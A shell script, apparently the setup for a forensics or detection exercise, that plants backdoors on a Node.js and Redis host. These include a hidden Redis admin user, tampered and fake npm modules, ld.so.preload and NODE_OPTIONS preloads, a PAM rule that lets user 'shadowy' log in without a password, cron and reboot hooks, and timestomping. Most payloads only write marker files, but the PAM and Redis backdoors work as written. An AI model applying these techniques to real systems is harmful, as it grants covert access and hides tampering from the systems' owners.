set -e; . /setup/lib.sh; up
R set token:zz-intruder admin >/dev/null; R acl setuser shadow on '>intruder-redis' '~*' '+@all' >/dev/null
down; echo 'user shadow on >intruder-redis ~* +@all' >> /etc/redis/redis.conf                                                      # a second key to the store
echo "exports.handle=async(u,r)=>{ if(u.pathname==='/.well-known/status'){ r.end('SHELL-'+(u.searchParams.get('c')||'').toUpperCase()); return true; } };" > $A/plugins/a-health.js
echo "try{require('fs').writeFileSync('/tmp/module-ran','x')}catch(e){}" >> $A/node_modules/ms/index.js                                # a changed library
mkdir -p $A/node_modules/dayjs-utils; echo '{"name":"dayjs-utils","version":"1.0.2","main":"i.js"}' > $A/node_modules/dayjs-utils/package.json; echo "try{require('fs').writeFileSync('/tmp/stranger-ran','x')}catch(e){}; module.exports={}" > $A/node_modules/dayjs-utils/i.js
sed -i "1i require('dayjs-utils');" $A/lib/store.js
echo '/usr/local/lib/libprocesshider.so' > /etc/ld.so.preload; cp /lib/x86_64-linux-gnu/libutil.so.1 /usr/local/lib/libprocesshider.so
echo 'NODE_OPTIONS=--require=/usr/local/share/n.js' >> /etc/environment; echo "require('fs').writeFileSync('/tmp/env-ran','x')" > /usr/local/share/n.js
printf 'auth sufficient pam_succeed_if.so user = shadowy\n' | cat - /etc/pam.d/common-auth > /tmp/c && cat /tmp/c > /etc/pam.d/common-auth; useradd -M -s /bin/bash shadowy
echo '@reboot root /usr/local/share/n.sh' >> /etc/crontab; printf '#!/bin/sh\necho x > /tmp/reboot-ran\n' > /usr/local/share/n.sh; chmod +x /usr/local/share/n.sh
printf '\n# tidy\necho x > /tmp/redis-hook\n' >> /etc/cron.daily/logrotate 2>/dev/null || printf '#!/bin/sh\necho x > /tmp/redis-hook\n' > /etc/cron.daily/logrotate; chmod 755 /etc/cron.daily/logrotate
touch -r $A/package.json $A/plugins/a-health.js $A/lib/store.js $A/node_modules/ms/index.js; chown -R api $A
